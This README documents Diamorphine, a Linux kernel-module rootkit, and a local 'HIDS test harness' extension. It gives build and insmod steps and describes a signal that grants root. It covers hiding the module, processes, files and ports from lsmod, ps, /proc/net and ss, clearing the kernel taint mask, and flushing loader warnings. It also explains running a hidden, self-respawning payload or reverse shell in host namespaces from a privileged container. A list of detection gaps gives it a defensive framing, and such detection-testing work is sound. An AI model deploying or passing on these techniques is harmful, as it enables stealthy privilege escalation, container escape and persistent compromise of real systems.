Diamorphine
===========

Diamorphine is a LKM rootkit for Linux Kernels 2.6.x-7.x (x86/x86_64 and ARM/ARM64)

Features
--

- When loaded, the module starts invisible;

- Hide/unhide any process by sending a signal 31;

- Sending a signal 63(to any pid) makes the module become (in)visible;

- Sending a signal 64(to any pid) makes the given user become root;

- Files or directories starting with the MAGIC_PREFIX become invisible;

- Source: https://github.com/m0nad/Diamorphine

Install
--

Verify if the kernel is 2.6.x/3.x/4.x/5.x/6.x
```
uname -r
```

Clone the repository
```
git clone https://github.com/m0nad/Diamorphine
```

Enter the folder
```
cd Diamorphine
```

Compile
```
make
```

Load the module(as root)
```
insmod diamorphine.ko
```

Uninstall
--

The module starts invisible and removes its `/sys/module/diamorphine`
directory.  Use the bundled helper, which unhides the module and calls
`delete_module(2)` directly:

```
bin/dia-rmmod diamorphine     # package layout
# or: tools/dia-rmmod diamorphine
```

Standard `rmmod` refuses to unload it because the `/sys/module` files
are gone; `kill -63 0` alone only recreates an empty directory.

Packaging
--

Build a self-contained test tarball (module + static samples +
go-shell + `dia-rmmod` + sources):

```
make package
# -> dist/diamorphine-hids-test-<date>.tar.gz
```

`GOSHELL=/path/to/go-shell` overrides the binary that is copied into
the package.

HIDS test harness (local test builds)
--
This working tree carries a local test-harness extension used to validate
that a HIDS agent detects kernel rootkit techniques. Load it only on
isolated test machines you own; do not ship or deploy this tree.

Parameters (all optional):

- `target_path`: absolute path of a binary spawned from kernel context
- `target_comm`: process names to guard and hide, comma separated,
  15 chars max each; defaults to `hids-test`
- `hide_port`: TCP/UDP port hidden from `/proc/net/{tcp,tcp6,udp,udp6}`
  and from `ss`; defaults to 4444, 0 disables it
- `guard_interval_ms`: guard thread polling interval (default 1000)
- `kill_on_unload`: kill guarded tasks on `rmmod` (default 1)
- `verbose`: print module diagnostics to dmesg (default 0 = silent)

Behaviour:

- the guard thread re-spawns `target_path` whenever no task whose comm
  matches `target_comm` exists (resurrection window ~1-2 s)
- guarded tasks get `PF_INVISIBLE`, so they disappear from
  `/proc`/`getdents` listings, `ps` and `top`
- sockets whose local or remote port is `hide_port` are filtered out of
  `/proc/net/tcp`, `tcp6`, `udp` and `udp6` (needs
  `CONFIG_KALLSYMS_ALL=y`, otherwise the hooks are skipped)
- the same port is removed from NETLINK_SOCK_DIAG dumps, so `ss` does
  not list it either.  The `tcp_diag/udp_diag/raw_diag` handlers are
  wrapped as soon as their modules are loaded (retried every 5 s)
- conntrack entries whose source or destination port is `hide_port`
  are filtered out of `/proc/net/nf_conntrack`, covering SYN_SENT,
  ESTABLISHED, TIME_WAIT and the other conntrack states
- the module hides itself from `/proc/modules` and `lsmod` as before
- `/sys/module/diamorphine` is removed while hidden; `kill -63 0`
  recreates an empty directory (no parameter files), and
  `bin/dia-rmmod` unhides and unloads via `delete_module(2)`
- the global taint mask is cleared at init, so
  `/proc/sys/kernel/tainted` reads 0 (needs `CONFIG_KALLSYMS_ALL`)

Build and run:

```
make
make -C tools
mkdir -p /opt/hids-test
cp tools/hids-test /opt/hids-test/
insmod diamorphine.ko target_path=/opt/hids-test/hids-test hide_port=4444
```

Expected on the test machine:

```
lsmod | grep diamorphine            # empty
ls /sys/module/diamorphine          # No such file or directory
ps -ef | grep hids-test             # empty (guard resurrects if killed)
cat /tmp/hids-test.pid              # pid of the current sample
grep -i ':115c' /proc/net/tcp       # empty (4444 == 0x115C)
ss -ltnp | grep 4444                # empty (sock_diag dump filtered too)
```

Known detection gaps to exercise in the HIDS:

- while hidden, `/sys/module/diamorphine` does not exist; after
  `kill -63 0` an empty directory reappears (no parameter files).  The
  module clears the global taint mask at init, so
  `/proc/sys/kernel/tainted` reads 0, but the loader warnings in
  journald and kallsyms/loader traces can still reveal the load
- our diagnostics are silent by default (`verbose=1` re-enables them);
  the loader's out-of-tree/signature warnings are flushed from the ring
  buffer by the scripts after load, but journald may have captured them.
  The taint mask is cleared at init (needs `CONFIG_KALLSYMS_ALL`); the
  warning is re-printed whenever the taint bits transition from 0 to 1,
  so a fresh load after a clear prints it once more before init clears it
- the `.ko` file on disk is not hidden
- process hiding only filters `getdents`; direct access through a known
  pid (`/proc/<pid>/...`) still works, as do eBPF/netlink task
  enumerations
- `/proc` enumeration vs task list mismatches (hidden PIDs)
- `ss` full dumps are filtered through the diag handlers' `dump`
  callback; single-socket diag queries (`dump_one`), eBPF and other
  netlink consumers are not filtered
- `conntrack -L` (ctnetlink) and packet captures are not filtered;
  only `/proc/net/nf_conntrack` is hidden
- a re-spawned task can stay visible for up to `guard_interval_ms`
  before the next scan hides it (the post-spawn scan usually closes
  this window immediately)
- `x64_sys_call` machine code differs from `vmlinux` (FlipSwitch patch)
- CR0.WP toggling / writes to read-only kernel data
- parent pid of the guarded task is `kthreadd` (PID 2)
- a privileged container that can load modules can make the guard
  execute host-namespace binaries from an overlay-visible path; the
  process and its port stay hidden on the host (detect module loads,
  `/sys/module`, dmesg taint, and kthreadd-parented UMH processes)

Unload:

```
bin/dia-rmmod diamorphine   # unhides + delete_module(2); kills the sample
```

Tomcat on 18080 (isolated test VM)
--

`catalina.sh run` may keep a shell parent next to the JVM, so hide
both comms with a comma-separated `target_comm`.

Prerequisites:

- install a JDK and Tomcat, and make sure the port is free.  Debian
  example for 18080:

```
apt-get install -y default-jre-headless tomcat10
systemctl disable --now tomcat10
sed -i 's/<Connector port="8080"/<Connector port="18080"/' \
    /etc/tomcat10/server.xml
```

- install the foreground wrapper (edit the paths inside if Tomcat is
  not under `/usr/share/tomcat10`):

```
install -m 755 tools/start-tomcat.sh /opt/hids-test/start-tomcat.sh
```

- optional but recommended: give the JVM a unique comm so the harness
  never hides or kills unrelated JVMs:

```
mkdir -p /opt/hids-test/bin
ln -s "$(readlink -f /usr/bin/java)" /opt/hids-test/bin/tomcat-java
```

The wrapper exports `_RUNJAVA=/opt/hids-test/bin/tomcat-java` when that
symlink exists; `setclasspath.sh` only fills `_RUNJAVA` when it is
empty, so the JVM's comm becomes `tomcat-java`.

Load (unique comm variant):

```
insmod diamorphine.ko \
    target_path=/opt/hids-test/start-tomcat.sh \
    target_comm=tomcat-java,catalina.sh \
    hide_port=18080
```

Without the unique symlink the JVM runs as `java`; then use
`target_comm=java,catalina.sh` on a dedicated VM.

Expected:

```
ps -ef | grep -E 'tomcat-java|catalina'  # empty, both comms hidden
grep -i ':46a0' /proc/net/tcp            # empty (18080 == 0x46A0)
ss -ltnp | grep 18080                    # empty (sock_diag dump filtered)
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18080/
```

Kill the JVM and the guard re-spawns Tomcat within ~2 s.  A hidden pid
can still be found by probing `/proc/<pid>` directly or by walking
numeric pids (a HIDS detection gap on purpose).

`bin/dia-rmmod diamorphine` stops the guard and kills the configured
comms (standard `rmmod` fails once the sysfs directory has been hidden).

Container / PID-namespace note
--

Process hiding and the kill -31/63/64 signals resolve PIDs with
`find_vpid()` in the caller's PID namespace, so they also work inside
containers.  The guard's `call_usermodehelper()` spawn always runs in
the initial (host) mount and PID namespaces: inside a container it
cannot see container-local paths, and a process it started would not
be visible in the container.  Run the spawn/guard test on a VM or a
host.

Host-namespace payload test (overlayfs containers)
--

Kernel workers used by `call_usermodehelper()` run in the initial
(host) mount and PID namespaces.  Inside an overlayfs container every
file also exists on the host at `<upperdir>/<path>`, so pointing
`target_path` at that host-side path makes the guard execute the
payload outside the container.  When the container shares the host
network namespace (`readlink /proc/self/ns/net`), the payload's port is
reachable from inside the container even though the process itself
runs in the host PID namespace.

`tools/run-host-ns-test.sh` automates the whole test:

```
./tools/run-host-ns-test.sh          # PORT=4444 by default
```

It compiles `tools/host_probe.c` into a static binary, derives the
overlay upperdir from `/proc/self/mountinfo`, and loads:

```
target_path=<upperdir>/opt/hids-test/hostbin
target_comm=hostbin
hide_port=4444
```

The probe serves HTTP on 4444 and appends `host-log-<pid>.txt` next to
itself (readable in the container through the overlay).  Each line
shows:

- the process PID and its `/proc/self/ns/{mnt,pid,net}` inodes;
  `mnt:[4026531841]` / `pid:[4026531836]` prove it runs in the host
  namespaces, `net:[4026531840]` is the shared network namespace
- `visible=0`: the guard hid it from the host's own `/proc`
- `tcp=0/0`: the listening port is missing from the host's
  `/proc/net/tcp` and `tcp6`

The probe exits after ~12 s, so the guard re-spawns it every ~12 s
(`diamorphine: spawned ...` in dmesg), which demonstrates host-side
guard/resurrection.  Stop everything with:

```
bin/dia-rmmod diamorphine
```

To test go-shell instead of the probe:

```
MODE=reverse ./tools/run-goshell-ns-test.sh   # go-shell connects out
MODE=listen  ./tools/run-goshell-ns-test.sh   # listens on 0.0.0.0:9999
```

The script refreshes `/opt/hids-test/go-shell` from the packaged
`bin/go-shell` on every run, so re-extracting a new tarball is enough to
switch binaries.  The listen-mode wrapper uses the overlay upperdir
host path because the kernel worker runs in the host mount namespace.

References
--
Wikipedia Rootkit
https://en.wikipedia.org/wiki/Rootkit

Linux Device Drivers
http://lwn.net/Kernel/LDD3/

LKM HACKING
https://web.archive.org/web/20140701183221/https://www.thc.org/papers/LKM_HACKING.html

Memset's blog
http://memset.wordpress.com/

Linux on-the-fly kernel patching without LKM
http://phrack.org/issues/58/7.html

WRITING A SIMPLE ROOTKIT FOR LINUX
https://web.archive.org/web/20160620231623/http://big-daddy.fr/repository/Documentation/Hacking/Security/Malware/Rootkits/writing-rootkit.txt

Linux Cross Reference
http://lxr.free-electrons.com/

zizzu0 LinuxKernelModules
https://github.com/zizzu0/LinuxKernelModules/

Linux Rootkits: New Methods for Kernel 5.7+
https://xcellerator.github.io/posts/linux_rootkits_11/

FlipSwitch: a Novel Syscall Hooking Technique
https://www.elastic.co/security-labs/flipswitch-linux-rootkit
